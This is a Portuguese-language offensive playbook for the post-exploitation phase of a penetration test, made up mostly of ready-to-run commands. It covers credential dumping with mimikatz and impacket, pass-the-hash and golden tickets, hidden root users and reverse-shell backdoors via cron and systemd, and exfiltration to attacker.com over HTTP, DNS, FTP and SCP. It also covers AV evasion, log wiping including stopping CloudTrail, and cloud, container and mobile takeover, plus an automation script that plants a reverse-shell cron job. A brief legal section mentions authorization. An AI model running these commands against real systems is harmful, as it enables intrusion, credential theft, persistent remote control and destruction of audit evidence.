# Fase 5 - Pós-Exploração

## O que é
A pós-exploração é a fase de **consolidação do acesso** e **exploração do sistema comprometido**. Após obter acesso inicial, esta fase foca em manter acesso, escalar privilégios, movimentação lateral e coleta de evidências.

---

## Objetivos Principais
- **Manter persistência** no sistema comprometido
- **Escalar privilégios** para root/administrator
- **Movimentação lateral** para outros sistemas
- **Coletar dados sensíveis** (credenciais, informações)
- **Documentar** todo o processo
- **Preparar evidências** para o relatório

---

## Diferença entre Exploração e Pós-Exploração

| Aspecto | Exploração | Pós-Exploração |
|---------|------------|----------------|
| **Foco** | Obter acesso | Consolidar acesso |
| **Objetivo** | Comprometer sistema | Explorar sistema |
| **Atividade** | Exploits, shells | Persistência, escalação |
| **Risco** | Muito Alto | Crítico |
| **Resultado** | Acesso inicial | Controle total |

---

## O que fazer (Checklist)

### Pós-Exploração Inicial
- Verificar tipo de acesso obtido
- Verificar permissões atuais
- Coletar informações do sistema
- Identificar sistema operacional
- Identificar arquitetura (x86/x64)

### Escalação de Privilégios
- Verificar sudo/sudoers
- Verificar SUID/SGID binaries
- Verificar kernel exploits
- Verificar configurações incorretas
- Explorar services

### Persistência
- Criar usuários ocultos
- Configurar backdoors
- Instalar keyloggers
- Configurar reverse shells persistentes

### Movimentação Lateral
- Coletar credenciais
- Mapear rede interna
- Explorar trust relationships
- Usar pass the hash/ticket

### Coleta de Dados
- Documentar tudo
- Coletar evidências
- Preparar para relatório

---

## Ferramentas Populares Detalhadas

| Ferramenta | Tipo | Descrição | Uso Principal |
|------------|------|-----------|---------------|
| **Metasploit** | CLI | Framework de exploração | Post-exploitation |
| **Meterpreter** | CLI | Shell avançado do Metasploit | Sistema compromiseado |
| **Impacket** | CLI | Biblioteca Python para protocolos | Pass the hash, Kerberos |
| **Bloodhound** | GUI/CLI | Mapeamento de Active Directory | AD enumeration |
| **Mimikatz** | CLI | Extração de credenciais Windows | Credential dumping |
| **Responder** | CLI | Poisoning de rede | LLMNR/NBT-NS poisoning |
| **CrackMapExec** | CLI | Ferramenta de rede | SMB, WinRM, SSH |
| **Evil-WinRM** | CLI | WinRM shell | Windows remote management |
| **Chisel** | CLI | Tunneling via HTTP | Port forwarding |
| **Ligolo-ng** | CLI | Tunneling proxy | Pivoting |
| **Rubeus** | CLI | Kerberos exploitation | Kerberoasting, AS-REP |
| **SharpHound** | CLI | Coletor de dados Bloodhound | AD enumeration |
| **PowerView** | CLI | Enumeração PowerShell | AD enumeration |
| **Seatbelt** | CLI | Auditoria de segurança | Security assessment |
| **SharpUp** | CLI | Verificação de escalação | Privilege escalation |

---

## Ferramentas do Kali Linux

### **meterpreter** - Shell Avançado
```bash
# Informações do sistema
sysinfo
getuid
getpid
getprivs
ps

# Arquivos
pwd
ls
cd
cat
download
upload
edit

# Rede
ipconfig
ifconfig
route
arp
netstat

# Dump de credenciais
hashdump
smart_migrate
load kiwi
creds_all

# Shell
shell
execute -f cmd.exe -i

# Persistência
run persistence -U -i 10 -p 4444 -r 192.168.1.100

# Post-exploitation modules
run post/windows/gather/enum_applications
run post/windows/gather/enum_logged_on_users
run post/linux/gather/enum_configs
run post/linux/gather/enum_network
```

### **mimikatz** - Extração de Credenciais
```bash
# Extrair credenciais
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords

# Extrair hash NTLM
mimikatz # sekurlsa::msv

# Kerberos
mimikatz # kerberos::list

# Pass the Hash
mimikatz # sekurlsa::pth /user:admin /ntlm:hash /domain:domain.com

# Golden Ticket
mimikatz # kerberos::golden /user:admin /domain:domain.com /sid:S-1-5-21-... /krbtgt:hash /ptt

# Silver Ticket
mimikatz # kerberos::golden /user:admin /domain:domain.com /sid:S-1-5-21-... /target:server.domain.com /service:cifs /rc4:hash /ptt
```

### **impacket** - Biblioteca Python
```bash
# Pass the Hash
psexec.py domain/user:hash@target.com
wmiexec.py domain/user:hash@target.com
smbexec.py domain/user:hash@target.com
atexec.py domain/user:hash@target.com "command"

# Kerberos
GetUserSPNs.py domain/user:password -request
GetNPUsers.py domain/ -usersfile users.txt -format hashcat

# DCSync
secretsdump.py domain/user:password@dc.domain.com

# Ticket operations
ticketConverter.py ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
```

### **bloodhound** - Mapeamento AD
```bash
# Coletor Python
bloodhound-python -u user -p password -d domain.com -c All

# SharpHound
SharpHound.exe -c All
SharpHound.exe -c All --stealth

# Análise
# Abrir BloodHound GUI
# Importar dados
# Analisar caminhos de ataque
```

### **crackmapexec** - Ferramenta de Rede
```bash
# SMB
crackmapexec smb target.com -u user -p password --shares
crackmapexec smb target.com -u user -p password -M mimikatz

# LDAP
crackmapexec ldap target.com -u user -p password --users
crackmapexec ldap target.com -u user -p password --groups

# SSH
crackmapexec ssh target.com -u user -p password

# WinRM
crackmapexec winrm target.com -u user -p password

# Kerberos
crackmapexec kerberos target.com -u user -p password
```

### **evil-winrm** - WinRM Shell
```bash
# Conectar
evil-winrm -i target.com -u user -p password

# Upload/Download
evil-winrm -i target.com -u user -p password -s /scripts/

# PowerShell
evil-winrm -i target.com -u user -p password -s /scripts/ -e /tools/
```

### **responder** - LLMNR/NBT-NS Poisoning
```bash
# Iniciar Responder
responder -I eth0 -wrf

# Capturar hashes
# Responder captura automaticamente hashes NTLM

# Crackar hashes
hashcat -m 5600 hashes.txt wordlist.txt
```

### **chisel** - Tunneling
```bash
# Servidor
chisel server --reverse --port 8080

# Cliente
chisel client target.com:8080 R:socks

# Port forwarding
chisel client target.com:8080 8888:localhost:8888
```

### **ligolo-ng** - Pivoting
```bash
# Proxy
ligolo-proxy -selfcert

# Agent
ligolo-agent -connect proxy:11601 -ignore-cert

# Interface
# Criar tunnel
# Configurar rota
```

### **rubeus** - Kerberos
```bash
# Kerberoasting
Rubeus.exe kerberoast /outfile:hashes.txt

# AS-REP Roasting
Rubeus.exe asreproast /outfile:hashes.txt

# Pass the Ticket
Rubeus.exe ptt /ticket:ticket.kirbi

# Golden Ticket
Rubeus.exe golden /krbtgt:hash /user:admin /domain:domain.com
```

### **powerup** - Escalação de Privilégios
```bash
# Importar PowerUp
Import-Module .\PowerUp.ps1

# Verificar vulnerabilidades
Invoke-AllChecks

# Instalar service
Invoke-ServiceAbuse -ServiceName "VulnerableService"

# DLL Hijacking
Write-ServiceBinary -Name "VulnerableService" -Path "C:\Windows\Temp\evil.exe"
```

### **linpeas** - Escalação Linux
```bash
# Executar
./linpeas.sh

# Verificar
# - SUID/SGID binaries
# - Capabilities
# - Sudoers
# - Cron jobs
# - Kernel exploits
```

---

## Técnicas de Escalação de Privilégios

### Linux
```bash
# SUID/SGID
find / -perm -4000 2>/dev/null
find / -perm -2000 2>/dev/null

# Sudoers
sudo -l

# Kernel exploits
uname -a
cat /etc/issue

# Capabilities
getcap -r / 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron*

# PATH hijacking
echo $PATH

# NFS no_root_squash
cat /etc/exports
```

### Windows
```bash
# Token impersonation
whoami /priv

# Service exploitation
sc query
sc qc "ServiceName"

# Unquoted service path
sc qc "ServiceName"

# DLL hijacking
# Verificar DLLs ausentes

# AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer

# Autorun
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

# Stored credentials
cmdkey /list
```

---

## Técnicas de Movimentação Lateral

### Pass the Hash
```bash
# Impacket
psexec.py domain/user:hash@target.com
wmiexec.py domain/user:hash@target.com
smbexec.py domain/user:hash@target.com

# CrackMapExec
crackmapexec smb target.com -u user -H hash

# Metasploit
use exploit/windows/smb/psexec
set SMBUser user
set SMBPass hash
```

### Pass the Ticket
```bash
# Exportar ticket
export KRB5CCNAME=ticket.ccache

# Usar ticket
psexec.py -k domain/user@target.com
wmiexec.py -k domain/user@target.com

# Golden Ticket
mimikatz # kerberos::golden /user:admin /domain:domain.com /sid:S-1-5-21-... /krbtgt:hash /ptt
```

### Kerberoasting
```bash
# Impacket
GetUserSPNs.py domain/user:password -request

# Rubeus
Rubeus.exe kerberoast /outfile:hashes.txt

# Crackar hashes
hashcat -m 13100 hashes.txt wordlist.txt
```

### LLMNR/NBT-NS Poisoning
```bash
# Responder
responder -I eth0 -wrf

# Capturar hashes
# Crackar hashes
hashcat -m 5600 hashes.txt wordlist.txt
```

---

## Técnicas de Persistência

### Linux
```bash
# Backdoor user
useradd -o -u 0 -g 0 -M -d /root root2
echo "root2:password" | chpasswd

# SSH key
mkdir -p /root/.ssh
echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys

# Cron job
echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/192.168.1.100/4444 0>&1'" | crontab -

# Systemd service
cat > /etc/systemd/system/backdoor.service << EOF
[Unit]
Description=Backdoor

[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/192.168.1.100/4444 0>&1'

[Install]
WantedBy=multi-user.target
EOF
systemctl enable backdoor.service
```

### Windows
```bash
# Registry key
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v backdoor /t REG_SZ /d "C:\Windows\Temp\backdoor.exe"

# Scheduled task
schtasks /create /tn "backdoor" /tr "C:\Windows\Temp\backdoor.exe" /sc onstart

# Service
sc create backdoor binPath= "C:\Windows\Temp\backdoor.exe" start= auto

# DLL hijacking
# Colocar DLL no diretório do aplicativo
```

---

## Coleta de Dados

### Informações do Sistema
```bash
# Linux
uname -a
cat /etc/os-release
hostname
ip addr
ifconfig
route -n
netstat -tuln
ps aux
cat /etc/passwd
cat /etc/shadow

# Windows
systeminfo
ipconfig /all
route print
netstat -ano
tasklist
net user
net localgroup administrators
```

### Credenciais
```bash
# Linux
cat /etc/shadow
cat /etc/passwd
find / -name "*.conf" -o -name "*.cfg" 2>/dev/null
find / -name "*.key" -o -name "*.pem" 2>/dev/null

# Windows
mimikatz # sekurlsa::logonpasswords
reg save HKLM\SAM C:\Windows\Temp\SAM
reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
reg save HKLM\SECURITY C:\Windows\Temp\SECURITY
```

### Arquivos Sensíveis
```bash
# Linux
find / -name "*.txt" -o -name "*.log" -o -name "*.conf" 2>/dev/null
find / -name "password*" -o -name "secret*" 2>/dev/null

# Windows
dir /s /b C:\Users\*.txt
dir /s /b C:\Users\*.log
dir /s /b C:\Users\password*
```

---

## Proxy/VPN/Tor - Anonimato

### VPN (Recomendado)
```bash
# Configurar VPN antes de iniciar pós-exploração
# Opções: NordVPN, ExpressVPN, Mullvad, ProtonVPN

# Verificar IP externo
curl ifconfig.me
curl icanhazip.com
```

### Tor
```bash
# Instalar Tor
sudo apt install tor

# Iniciar Tor
sudo service tor start

# Usar com Proxychains
proxychains ssh user@target.com
proxychains crackmapexec smb target.com -u user -p password
```

### Proxychains
```bash
# Configurar /etc/proxychains4.conf
# Adicionar: socks5 127.0.0.1 9050

# Usar com qualquer ferramenta
proxychains evil-winrm -i target.com -u user -p password
proxychains impacket-psexec domain/user:hash@target.com
```

---

## Rate Limiting e Evasão

### Controle de Taxa
```bash
# crackmapexec com delay
crackmapexec smb target.com -u user -p password --shares --delay 1

# evil-winrm com delay
evil-winrm -i target.com -u user -p password

# ssh com timeout
ssh -o ConnectTimeout=10 user@target.com
```

### Evasão de AV/EDR
```bash
# Encoders
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -e x86/shikata_ga_nai -f exe > encoded.exe

# Packers
# - UPX
# - VMProtect
# - Themida

# Custom encoders
# - Veil
# - Shellter

# In-memory execution
# - PowerShell
# - Reflective DLL injection
```

### Evasão de Forense
```bash
# Limpar logs
# Linux
echo "" > /var/log/auth.log
echo "" > /var/log/syslog
echo "" > /var/log/apache2/access.log
echo "" > /var/log/apache2/error.log

# Windows
wevtutil cl Security
wevtutil cl System
wevtutil cl Application

# Timestomping
touch -r /bin/ls /tmp/backdoor
```

---

## Mimikatz Avançado

### Extração de Credenciais
```bash
# Logon passwords
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords

# MSV
mimikatz # sekurlsa::msv

# Kerberos
mimikatz # sekurlsa::kerberos

# CredMan
mimikatz # credman

# Vault
mimikatz # vault::cred
mimikatz # vault::list
```

### Pass the Hash/NTLM
```bash
# Pass the Hash
mimikatz # sekurlsa::pth /user:admin /ntlm:hash /domain:domain.com

# Pass the NTLM
mimikatz # sekurlsa::pth /user:admin /ntlm:hash /domain:domain.com /run:cmd.exe

# Overpass the Hash
mimikatz # sekurlsa::pth /user:admin /ntlm:hash /domain:domain.com /ptt
```

### Kerberos Attacks
```bash
# Golden Ticket
mimikatz # kerberos::golden /user:admin /domain:domain.com /sid:S-1-5-21-... /krbtgt:hash /ptt

# Silver Ticket
mimikatz # kerberos::golden /user:admin /domain:domain.com /sid:S-1-5-21-... /target:server.domain.com /service:cifs /rc4:hash /ptt

# Diamond Ticket
mimikatz # kerberos::golden /user:admin /domain:domain.com /sid:S-1-5-21-... /krbtgt:hash /ptt /diamond

# Ticket convert
mimikatz # kerberos::ptt ticket.kirbi
```

### LSASS Dump
```bash
# Dump LSASS
mimikatz # sekurlsa::minidump lsass.dmp

# Parse dump
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

---

## Impacket Avançado

### Pass the Hash/NTLM
```bash
# PsExec
psexec.py domain/user:hash@target.com
psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:da76f...

# WMIExec
wmiexec.py domain/user:hash@target.com
wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:da76f...

# SMBExec
smbexec.py domain/user:hash@target.com
smbexec.py -hashes aad3b435b51404eeaad3b435b51404ee:da76f...

# ATExec
atexec.py domain/user:hash@target.com "whoami"
atexec.py -hashes aad3b435b51404eeaad3b435b51404ee:da76f... "whoami"

# DCOMExec
dcomexec.py domain/user:hash@target.com
```

### Kerberos
```bash
# Kerberoasting
GetUserSPNs.py domain/user:password -request
GetUserSPNs.py domain/user:password -request -outputfile hashes.txt

# AS-REP Roasting
GetNPUsers.py domain/ -usersfile users.txt -format hashcat
GetNPUsers.py domain/ -usersfile users.txt -format hashcat -outputfile hashes.txt

# Ticket operations
ticketConverter.py ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache

# Pass the Ticket
psexec.py -k domain/user@target.com
wmiexec.py -k domain/user@target.com
```

### DCSync
```bash
# DCSync
secretsdump.py domain/user:password@dc.domain.com
secretsdump.py -hashes aad3b435b51404eeaad3b435b51404ee:da76f...@dc.domain.com

# Dump all
secretsdump.py -just-dc domain/user:password@dc.domain.com
secretsdump.py -just-dc-ntlm domain/user:password@dc.domain.com
```

### SAM/SYSTEM Dump
```bash
# Local SAM
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# Remote SAM
secretsdump.py domain/user:hash@target.com -sam SAM -system SYSTEM -security SECURITY
```

---

## Bloodhound Avançado

### Coleta de Dados
```bash
# Python collector
bloodhound-python -u user -p password -d domain.com -c All
bloodhound-python -u user -p password -d domain.com -c All -ns 192.168.1.100

# SharpHound
SharpHound.exe -c All
SharpHound.exe -c All --stealth
SharpHound.exe -c All --exclude-domain controller.domain.com

# PowerShell
Import-Module .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Temp
```

### Análise
```bash
# Abrir BloodHound GUI
bloodhound

# Importar dados
# Arrastar arquivos JSON para interface

# Analisar caminhos de ataque
# - Shortest Path to Domain Admin
# - Shortest Path to Enterprise Admin
# - Find All Kerberoastable Users
# - Find All AS-REP Roastable Users

# Queries personalizadas
# Cypher queries
MATCH (n:User {hasspn:true}) RETURN n
```

---

## CrackMapExec Avançado

### SMB
```bash
# Listar shares
crackmapexec smb target.com -u user -p password --shares

# Listar users
crackmapexec smb target.com -u user -p password --users

# Listar groups
crackmapexec smb target.com -u user -p password --groups

# Executar comando
crackmapexec smb target.com -u user -p password -x "whoami"

# Mimikatz
crackmapexec smb target.com -u user -p password -M mimikatz

# LSA dump
crackmapexec smb target.com -u user -p password -M lsa-secrets

# SAM dump
crackmapexec smb target.com -u user -p password -M sam
```

### LDAP
```bash
# Listar users
crackmapexec ldap target.com -u user -p password --users

# Listar groups
crackmapexec ldap target.com -u user -p password --groups

# Listar computers
crackmapexec ldap target.com -u user -p password --computers

# Kerberoasting
crackmapexec ldap target.com -u user -p password --kerberoasting output.txt

# AS-REP Roasting
crackmapexec ldap target.com -u user -p password --asreproast output.txt
```

### SSH
```bash
# Testar credenciais
crackmapexec ssh target.com -u user -p password

# Executar comando
crackmapexec ssh target.com -u user -p password -x "whoami"
```

### WinRM
```bash
# Testar credenciais
crackmapexec winrm target.com -u user -p password

# Executar comando
crackmapexec winrm target.com -u user -p password -x "whoami"
```

---

## Técnicas de Limpeza

### Linux
```bash
# Limpar logs
echo "" > /var/log/auth.log
echo "" > /var/log/syslog
echo "" > /var/log/apache2/access.log
echo "" > /var/log/apache2/error.log
echo "" > /var/log/nginx/access.log
echo "" > /var/log/nginx/error.log

# Limpar bash history
history -c
echo "" > ~/.bash_history
rm -f ~/.bash_history

# Limpar arquivos temporários
rm -rf /tmp/*
rm -rf /var/tmp/*

# Remover backdoors
rm -f /etc/systemd/system/backdoor.service
systemctl disable backdoor.service
crontab -r
```

### Windows
```bash
# Limpar logs
wevtutil cl Security
wevtutil cl System
wevtutil cl Application
wevtutil cl Setup

# Limpar PowerShell history
Remove-Item (Get-PSReadLineOption).HistorySavePath

# Limpar MRU
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs" /f
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU" /f

# Remover backdoors
reg delete "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v backdoor /f
schtasks /delete /tn "backdoor" /f
sc delete backdoor
```

---

## Anti-Forensics

### Timestomping
```bash
# Linux
touch -r /bin/ls /tmp/backdoor
cp -p /bin/ls /tmp/backdoor

# Windows
# Usar timestomp do Metasploit
timestomp C:\Windows\Temp\backdoor.exe -m "01/01/2020 00:00:00"
```

### Log Manipulation
```bash
# Linux
# Editar logs
vi /var/log/auth.log
# Remover linhas específicas
sed -i '/attacker/d' /var/log/auth.log

# Windows
# Editar logs
# Usar ferramentas como Invoke-Phant0m
```

### File Overwriting
```bash
# Sobrescrever arquivos
# Linux
dd if=/dev/zero of=/tmp/backdoor bs=1M count=10
shred -vfz -n 10 /tmp/backdoor

# Windows
# Usar cipher
cipher /w:C:\Windows\Temp
```

---

## Exfiltração de Dados

### Técnicas de Exfiltração
```bash
# HTTP/HTTPS
curl -X POST -d @data.txt http://attacker.com/exfil

# DNS
cat data.txt | xxd -p | sed 's/.\{16\}/&./g' | while read line; do nslookup $line.attacker.com; done

# ICMP
# Usar ferramentas como icmpsh

# FTP
ftp attacker.com
put data.txt

# SCP
scp data.txt user@attacker.com:/tmp/

# SMB
smbclient //attacker.com/share -c "put data.txt"
```

### Ferramentas de Exfiltração
```bash
# DNS exfil
# dns2tcp
# iodine

# HTTP exfil
# curl
# wget
# Invoke-WebRequest

# ICMP exfil
# icmpsh
# hping3
```

---

## C2 Frameworks

### Cobalt Strike
```bash
# Setup
# https://www.cobaltstrike.com/

# Listener
listeners
http [name] [port]

# Payload
payloads http [listener] [output]

# Beacon
beacon_sleep 60
beacon_checkin
beacon_shell
beacon_download
beacon_upload
```

### Sliver
```bash
# Setup
# https://github.com/BishopFox/sliver

# Gerar implant
generate --mtls 192.168.1.100 --os windows --arch amd64
generate --http 192.168.1.100 --os linux --arch amd64

# Listener
mtls --lhost 192.168.1.100
http --lhost 192.168.1.100

# Sessions
sessions
use [session]
```

### Mythic
```bash
# Setup
# https://github.com/its-a-feature/Mythic

# Gerar payload
# Via interface web

# Listeners
# Via interface web

# Operations
# Via interface web
```

### Brute Ratel
```bash
# Setup
# https://bruteratel.com/

# Gerar payload
# Via interface

# Listeners
# Via interface

# Operations
# Via interface
```

---

## Scripts de Automação

### Script de Pós-Exploração Completa
```bash
#!/bin/bash
# post_exploit.sh - Pós-exploração automatizada

TARGET=$1
OUTPUT="post_$(date +%Y%m%d_%H%M%S)"

mkdir -p $OUTPUT

echo "[*] Iniciando pós-exploração para: $TARGET"

# 1. Informações do Sistema
echo "[+] Coletando informações do sistema..."
ssh $TARGET "uname -a; cat /etc/os-release; hostname; ip addr; route -n; netstat -tuln; ps aux" > $OUTPUT/sysinfo.txt 2>&1

# 2. Credenciais
echo "[+] Coletando credenciais..."
ssh $TARGET "cat /etc/shadow; cat /etc/passwd" > $OUTPUT/credentials.txt 2>&1

# 3. Arquivos sensíveis
echo "[+] Coletando arquivos sensíveis..."
ssh $TARGET "find / -name '*.conf' -o -name '*.cfg' -o -name '*.key' -o -name '*.pem' 2>/dev/null" > $OUTPUT/sensitive_files.txt 2>&1

# 4. Escalação de privilégios
echo "[+] Verificando escalação de privilégios..."
ssh $TARGET "sudo -l; find / -perm -4000 2>/dev/null; find / -perm -2000 2>/dev/null" > $OUTPUT/privesc.txt 2>&1

# 5. Persistência
echo "[+] Configurando persistência..."
ssh $TARGET "echo '* * * * * /bin/bash -c \"bash -i >& /dev/tcp/192.168.1.100/4444 0>&1\"' | crontab -" > $OUTPUT/persistence.txt 2>&1

echo "[*] Pós-exploração completa! Resultados em: $OUTPUT/"
```

---

## Template de Relatório - Pós-Exploração

### Estrutura do Relatório
```markdown
# Relatório de Pós-Exploração

## 1. Resumo Executivo
- Data: [DATA]
- Alvo: [ALVO]
- Acesso obtido: [TIPO]
- Privilégio: [NÍVEL]

## 2. Informações Coletadas
### 2.1 Sistema
| Informação | Valor |
|------------|-------|
| SO | [SO] |
| Kernel | [KERNEL] |
| Hostname | [HOSTNAME] |
| IP | [IP] |

### 2.2 Usuários
| Usuário | Perfil | Grupos |
|---------|--------|--------|
| admin | Administrador | Administrators |
| user | Padrão | Users |

### 2.3 Arquivos Sensíveis
| Arquivo | Conteúdo | Sensibilidade |
|---------|----------|---------------|
| /etc/shadow | [CONTEÚDO] | Crítica |
| config.db | [CONTEÚDO] | Alta |

## 3. Escalação de Privilégios
### 3.1 Técnicas Utilizadas
| Técnica | Status | Resultado |
|---------|--------|-----------|
| SUID binary | Bem-sucedida | root |
| Sudo misconfiguration | Bem-sucedida | root |

## 4. Movimentação Lateral
### 4.1 Sistemas Acessados
| Sistema | Método | Privilégio |
|---------|--------|------------|
| server01 | Pass the Hash | admin |
| server02 | Kerberos | user |

## 5. Credenciais Coletadas
| Usuário | Hash/Ticket | Sistema |
|---------|-------------|---------|
| admin | [HASH] | domain.com |
| root | [HASH] | server01 |

## 6. Persistência
### 6.1 Backdoors Instalados
| Tipo | Local | Status |
|------|-------|--------|
| Cron job | /etc/crontab | Ativo |
| SSH key | /root/.ssh/authorized_keys | Ativo |

## 7. Impacto
### 7.1 Impacto Técnico
- [IMPACTO TÉCNICO]

### 7.2 Impacto de Negócio
- [IMPACTO DE NEGÓCIO]

## 8. Recomendações
### 8.1 Imediatas
- [RECOMENDAÇÃO]

### 8.2 Curto Prazo
- [RECOMENDAÇÃO]

## 9. Anexos
- Resultados brutos
- Logs de ferramentas
- Evidências
```

---

## Considerações Legais
- **Autorização**: Sempre ter autorização formal do alvo
- **Escopo**: Respeitar os limites definidos no contrato
- **Logging**: Documentar todas as ações realizadas
- **Responsabilidade**: Não causar danos ao alvo
- **Dados**: Não exfiltrar dados reais (apenas evidências)
- **Limpeza**: Remover todos os artefatos após teste
- **Sigilo**: Não divulgar vulnerabilidades encontradas

---

## Melhores Práticas
1. **Documentar tudo** desde o início
2. **Manter acesso** sem ser detectado
3. **Coletar evidências** suficientes
4. **Não causar danos** ao sistema
5. **Limpar artefatos** após teste
6. **Manter sigilo** sobre vulnerabilidades
7. **Validar explorações** manualmente
8. **Relatar imediatamente** vulnerabilidades críticas
9. **Seguir metodologia** padrão
10. **Atualizar ferramentas** antes de usar

---

## Exemplo de Fluxo Completo

```bash
# 1. Verificar acesso
sysinfo
getuid

# 2. Escalação de privilégios
run post/linux/gather/enum_configs
exploit/unix/local/service_privilege_escalation

# 3. Coleta de credenciais
hashdump
run post/linux/gather/hashdump

# 4. Movimentação lateral
psexec.py domain/user:hash@target.com

# 5. Persistência
run persistence -U -i 10 -p 4444 -r 192.168.1.100

# 6. Coleta de dados
download /etc/shadow
download /etc/passwd

# 7. Limpeza
# Remover artefatos

# 8. Relatório
# Compilar todas as evidências em relatório final
```

---

## 12. Cloud Post-Exploitation (AWS, Azure, GCP)

### 12.1 AWS Post-Exploitation

#### 12.1.1 Ferramentas AWS

- **Pacu** - Framework de exploração AWS
- **Stratus Red Team** - Simulação de ataques
- **IAM Access Analyzer** - Análise de permissões
- **Prowler 4.x** - Auditoria avançada com relatórios
- **Steampipe** - Query de infraestrutura como código
- **CloudQuery** - Inventário de recursos cloud

#### 12.1.2 Técnicas AWS

```bash
# Escalação de privilégios
aws iam create-access-key --user-name admin-user
aws iam attach-user-policy --user-name my-user --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Movimentação lateral
aws sts assume-role --role-arn arn:aws:iam::account-id:role/role-name --role-session-name session

# Coleta de dados
aws s3 sync s3://sensitive-bucket ./exfil
aws dynamodb scan --table-name sensitive-table

# Persistência
aws iam create-user --user-name backdoor
aws iam create-access-key --user-name backdoor

# Encobrimento
aws cloudtrail stop-logging
aws logs delete-log-group --log-group-name CloudTrail
```

### 12.2 Azure Post-Exploitation

#### 12.2.1 Ferramentas Azure

- **AADInternals** - Exploração Azure AD
- **ROADtools** - Framework de exploração
- **AzureHound** - Coletor BloodHound

#### 12.2.2 Técnicas Azure

```bash
# Escalação de privilégios
az role assignment create --assignee user@target.com --role "Owner"

# Movimentação lateral
az ad app credential reset --id app-id

# Coleta de dados
az keyvault secret show --vault-name vault --name secret
az storage blob download --account-name account --container-name container --name file

# Persistência
az ad app credential reset --id app-id --append
```

### 12.3 GCP Post-Exploitation

#### 12.3.1 Ferramentas GCP

- **Stratus Red Team** - Simulação GCP
- **gcp-iam-collector** - Coletor de políticas

#### 12.3.2 Técnicas GCP

```bash
# Escalação de privilégios
gcloud projects add-iam-policy-binding project-id --member=user:user@target.com --role=roles/owner

# Movimentação lateral
gcloud compute instances add-ssh-key instance-name --metadata=ssh-keys=my-key

# Coleta de dados
gsutil cp gs://bucket-name/file ./
gcloud sql instances describe instance-name

# Persistência
gcloud compute instances add-metadata instance-name --metadata-from-file=startup-script=startup.sh
```

## 13. Container Post-Exploitation (Docker, Kubernetes)

### 13.1 Docker Post-Exploitation

#### 13.1.1 Ferramentas Docker

- **Deepce** - Enumeração de containers
- **PEASS-ng** - Privilege Escalation
- **LinPEAS/WinPEAS** - Enumeração
- **Falcos** - Detecção de ameaças em runtime
- **Sysdig** - Monitoramento e segurança
- **Tracee** - Runtime security e forense

#### 13.1.2 Técnicas Docker

```bash
# Verificar acesso
id
cat /etc/passwd

# Escalação de privilégios
# Método 1: Mount do host
docker run -v /:/host -it ubuntu chroot /host

# Método 2: Acesso a Docker socket
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu

# Método 3: Variáveis de ambiente
env | grep -i password
cat /proc/1/environ

# Coleta de dados
cat /host/etc/shadow
cat /host/etc/passwd

# Persistência
echo "* * * * * root /bin/bash -i >& /dev/tcp/attacker/4444 0>&1" >> /host/etc/crontab
```

### 13.2 Kubernetes Post-Exploitation

#### 13.2.1 Ferramentas Kubernetes

- **kubeletctl** - Exploração de kubelet
- **CDK** - Container Development Kit
- **PEASS-ng** - Privilege Escalation

#### 13.2.2 Técnicas Kubernetes

```bash
# Coleta de secrets
kubectl get secrets --all-namespaces -o yaml

# Escalação de privilégios
kubectl create clusterrolebinding my-binding --clusterrole=admin --user=my-user

# Movimentação lateral
kubectl run pod-2 --image=malicious-image --restart=Never

# Persistência
kubectl create deployment my-deployment --image=malicious-image

# Coleta de dados
kubectl exec -it pod-1 -- cat /etc/shadow
```

## 14. Mobile Post-Exploitation (iOS/Android)

### 14.1 Android Post-Exploitation

#### 14.1.1 Ferramentas Android

- **Frida** - Instrumentação dinâmica
- **r2frida** - Bridge entre Radare2 e Frida
- **Objection** - Framework de exploração com comandos prontos
- **Termux** - Terminal Android

#### 14.1.2 Técnicas Android

```bash
# Coleta de dados
adb shell cat /data/data/com.package.name/databases/db
adb shell cat /data/data/com.package.name/shared_prefs/prefs.xml

# Acesso a dados sensíveis
adb shell run-as com.package.name cat databases/db

# Coleta de credenciais
adb shell cat /data/data/com.package.name/shared_prefs/credentials.xml

# Persistência
adb shell am start -n com.package.name/.MainActivity

# Exfiltração
adb pull /data/data/com.package.name/ ./exfil
```

### 14.2 iOS Post-Exploitation

#### 14.2.1 Ferramentas iOS

- **Frida** - Instrumentação dinâmica
- **r2frida** - Bridge entre Radare2 e Frida
- **Objection** - Framework de exploração com comandos prontos
- **keychain-dumper** - Extração de keychain

#### 14.2.2 Técnicas iOS

```bash
# Coleta de dados
cat /var/mobile/Containers/Data/Application/UUID/Documents/file

# Extração de keychain
keychain-dumper -a
keychain-dumper -p com.package.name

# Coleta de credenciais
frida -U -l keychain_dump.js com.package.name

# Persistência
# Criar symlink para automático

# Exfiltração
scp -r /var/mobile/Containers/Data/Application/UUID/ attacker@ip:/tmp/
```

---

## 15. Métricas de Sucesso da Pós-Exploração

### 15.1 Métricas Quantitativas

| Métrica | Meta | Descrição |
|---------|------|-----------|
| Escalação de privilégios | >80% dos alvos | Root/admin obtido |
| Credenciais coletadas | 100% das acessíveis | Senhas, hashes, tokens |
| Dados exfiltrados | 100% dos críticos | Provas de acesso |
| Persistência estabelecida | 100% dos alvos | Acesso mantido |
